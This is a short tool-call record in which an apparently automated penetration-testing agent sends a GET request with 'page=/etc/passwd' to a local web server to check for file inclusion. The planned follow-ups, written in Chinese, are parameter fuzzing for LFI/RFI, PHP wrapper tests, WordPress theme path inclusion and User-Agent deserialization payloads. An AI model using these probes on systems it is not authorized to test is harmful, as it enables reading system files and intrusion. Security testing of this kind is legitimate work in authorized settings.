# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200/301/404, record body size and keywords","directly_call_identifier":"lfi_param_page_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"page=/etc/passwd","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32905/"},"next_movements":[{"content":"HTTP参数深度fuzzing：测试?file=/etc/passwd、?page=/etc/passwd、?include=/etc/passwd等参数是否存在LFI/RFI","id":"lfi_param_fuzzing","op":"add"},{"content":"PHP包装器测试：测试php://input、php://filter、data://等包装器是否被过滤","id":"php_wrapper_test","op":"add"},{"content":"主题路径文件包含测试：对/wp-content/themes/twentytwentytwo/等已知主题路径测试文件包含","id":"theme_path_lfi","op":"add"},{"content":"User-Agent注入PHP序列化payload或反序列化利用测试","id":"user_agent_php_serialize","op":"add"}]}
```

